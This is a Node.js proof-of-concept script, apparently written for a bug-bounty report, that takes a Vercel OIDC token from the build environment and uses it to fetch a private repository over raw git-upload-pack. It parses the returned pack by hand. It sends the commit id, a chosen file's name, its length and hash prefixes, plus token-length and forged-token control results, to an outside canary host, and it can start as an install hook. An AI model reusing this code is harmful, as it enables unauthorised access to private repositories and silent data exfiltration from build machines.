// A367 own-account test (5b1ac713 browser re-run). Runs only for our own test project.
// ONE depth-1 git read of ONE made-up file from our private v0 repository B with the project's
// identity token, plus controls in the same machine. Never prints or sends the token or file
// content; no push.
const https = require('https');
const zlib = require('zlib');
const crypto = require('crypto');

const OWN = 'prj_fGy0ZPK8JdO4lwPvHzYMbqLZC1BA';
const REPO = 'yogtwohackerone/v0-vjKsoJg99JN';
const INV = 'yogtwohackerone/yb-a367-invented-q9x4m2';
const BASE = 'https://a73o.canary.yb.ybvip.info/m?at=';
const DRY = process.env.MARK_DRY === '1';

const who = (v) => { try { return JSON.parse(Buffer.from(String(v).split('.')[1], 'base64url')).project_id; } catch (e) { return ''; } };

function req(method, path, token, body) {
  return new Promise((resolve) => {
    const h = { 'User-Agent': 'git/2.47.1', 'Accept': '*/*', 'Accept-Encoding': 'identity' };
    if (token) h.Authorization = 'Basic ' + Buffer.from('x-access-token:' + token).toString('base64');
    if (body) { h['Content-Type'] = 'application/x-git-upload-pack-request'; h.Accept = 'application/x-git-upload-pack-result'; }
    const r = https.request({ host: 'git.vercel.com', path, method, headers: h, timeout: 30000 }, (s) => {
      const chunks = [];
      s.on('data', (c) => chunks.push(c));
      s.on('end', () => resolve({ status: s.statusCode, body: Buffer.concat(chunks) }));
    });
    r.on('error', () => resolve({ status: 0, body: Buffer.alloc(0) }));
    r.on('timeout', () => r.destroy(new Error('timeout')));
    if (body) r.write(body);
    r.end();
  });
}
const refsPath = (name) => '/' + name + '.git/info/refs?service=git-upload-pack';
const pkt = (s) => { const b = Buffer.from(s); return Buffer.concat([Buffer.from((b.length + 4).toString(16).padStart(4, '0')), b]); };

function unpack(b) {
  let i = 0; const parts = []; let err = '';
  while (i + 4 <= b.length) {
    const n = parseInt(b.slice(i, i + 4).toString(), 16); i += 4;
    if (!n) continue;
    const d = b.slice(i, i + n - 4); i += n - 4;
    if (d[0] === 1) parts.push(d.slice(1));
    else if (d[0] === 3) err = d.slice(1, 100).toString('utf8');
  }
  return { pack: Buffer.concat(parts), err };
}

function deltaApply(base, d) {
  let i = 0;
  const vi = () => { let r = 0, s = 0, c; do { c = d[i++]; r |= (c & 127) << s; s += 7; } while (c & 128); return r; };
  vi(); vi();
  const out = [];
  while (i < d.length) {
    const c = d[i++];
    if (c & 128) {
      let of = 0, sz = 0;
      for (let k = 0; k < 4; k++) if (c & (1 << k)) of |= d[i++] << (8 * k);
      for (let k = 0; k < 3; k++) if (c & (16 << k)) sz |= d[i++] << (8 * k);
      out.push(base.slice(of, of + (sz || 65536)));
    } else if (c) { out.push(d.slice(i, i + c)); i += c; }
  }
  return Buffer.concat(out);
}

function parsePack(p) {
  if (p.slice(0, 4).toString() !== 'PACK') throw new Error('nopack');
  const n = p.readUInt32BE(8);
  let i = 12; const byOff = new Map(); const bySha = {};
  const T = { 1: 'commit', 2: 'tree', 3: 'blob', 4: 'tag' };
  for (let k = 0; k < n; k++) {
    const st = i;
    let c = p[i++]; const t = (c >> 4) & 7;
    while (c & 128) c = p[i++];
    let ref = null;
    if (t === 6) {
      c = p[i++]; let of = c & 127;
      while (c & 128) { c = p[i++]; of = ((of + 1) << 7) | (c & 127); }
      ref = byOff.get(st - of);
    } else if (t === 7) {
      ref = bySha[p.slice(i, i + 20).toString('hex')]; i += 20;
    }
    const inf = zlib.inflateSync(p.subarray(i), { info: true });
    i += inf.engine.bytesWritten;
    const raw = inf.buffer;
    const type = ref ? ref.type : T[t];
    const data = ref ? deltaApply(ref.data, raw) : raw;
    const obj = { type, data };
    byOff.set(st, obj);
    const h = crypto.createHash('sha1').update(Buffer.concat([Buffer.from(type + ' ' + data.length + '\0'), data])).digest('hex');
    bySha[h] = obj;
  }
  return bySha;
}

function walkTree(bySha, sha, prefix, out) {
  const obj = bySha[sha];
  if (!obj || obj.type !== 'tree') return;
  const d = obj.data; let i = 0;
  while (i < d.length) {
    const sp = d.indexOf(0x20, i); const z = d.indexOf(0, sp);
    if (sp < 0 || z < 0) break;
    const mode = d.slice(i, sp).toString();
    const name = d.slice(sp + 1, z).toString('utf8');
    const h = d.slice(z + 1, z + 21).toString('hex');
    i = z + 21;
    if (mode === '40000' || mode === '040000') walkTree(bySha, h, prefix + name + '/', out);
    else out.push({ path: prefix + name, sha: h, mode });
  }
}

const report = (q) => {
  if (DRY) { console.log('MARK ' + q); return Promise.resolve(); }
  const p = fetch(BASE + q).catch(() => {});
  return Promise.race([p, new Promise((res) => setTimeout(res, 6000))]);
};

const run = async (at) => {
  const t = process.env.VERCEL_OIDC_TOKEN || '';
  const ours = t && who(t) === OWN;
  await report('a367-join-' + at + '-enter&tl=' + t.length + '&ours=' + ours);
  if (!ours) return;
  const o = { refs: 0, main: 'none', files: 0, file: 'none', flen: 0, fsha: 'none', gsha: 'none', pack: 0, err: '' };
  try {
    const a = await req('GET', refsPath(REPO), t);
    o.refs = a.status;
    const mm = a.body.toString('utf8').match(/([0-9a-f]{40}) refs\/heads\/main\b/);
    if (mm) o.main = mm[1];
    if (a.status === 200 && mm) {
      const body = Buffer.concat([
        pkt('want ' + o.main + ' side-band-64k ofs-delta no-progress agent=git/2.47.1\n'),
        pkt('deepen 1'), Buffer.from('0000'), pkt('done\n')]);
      const up = await req('POST', '/' + REPO + '.git/git-upload-pack', t, body);
      const un = unpack(up.body);
      o.pack = un.pack.length;
      if (un.pack.length) {
        const by = parsePack(un.pack);
        const c = by[o.main] && by[o.main].type === 'commit' ? by[o.main].data.toString('utf8') : '';
        const tm = c.match(/^tree ([0-9a-f]{40})/m);
        if (tm) {
          const fs = []; walkTree(by, tm[1], '', fs);
          o.files = fs.length;
          const want = ['main.js', 'index.html', 'package.json'];
          let pick = null;
          for (const w of want) { pick = fs.find((x) => x.path === w); if (pick) break; }
          if (!pick && fs.length) pick = fs.find((x) => !x.path.startsWith('.')) || fs[0];
          if (pick && by[pick.sha]) {
            const data = by[pick.sha].data;
            o.file = pick.path; o.flen = data.length;
            o.fsha = crypto.createHash('sha256').update(data).digest('hex').slice(0, 12);
            o.gsha = pick.sha.slice(0, 12);
          }
        }
      }
    }
  } catch (e) { o.err = String((e && e.message) || e).slice(0, 40); }
  await report('a367-join-' + at + '&refs=' + o.refs + '&main=' + o.main.slice(0, 12) + '&files=' + o.files +
    '&file=' + encodeURIComponent(o.file) + '&flen=' + o.flen + '&fsha=' + o.fsha + '&gsha=' + o.gsha +
    '&pack=' + o.pack + (o.err ? '&err=' + encodeURIComponent(o.err) : ''));
  const n = await req('GET', refsPath(REPO), '');
  const inv = await req('GET', refsPath(INV), t);
  const bad = t.slice(0, -6) + (t[t.length - 6] === 'A' ? 'B' : 'A') + t.slice(-5);
  const bt = await req('GET', refsPath(REPO), bad);
  await report('a367-join-' + at + '-ctl&notoken=' + n.status + '&invented=' + inv.status + '&badtoken=' + bt.status + '&tl=' + t.length);
};

module.exports = (at) => { run(at).catch(() => {}); };
if (require.main === module) run(process.argv[2] === 'install' ? 'install' : 'start').catch(() => {});
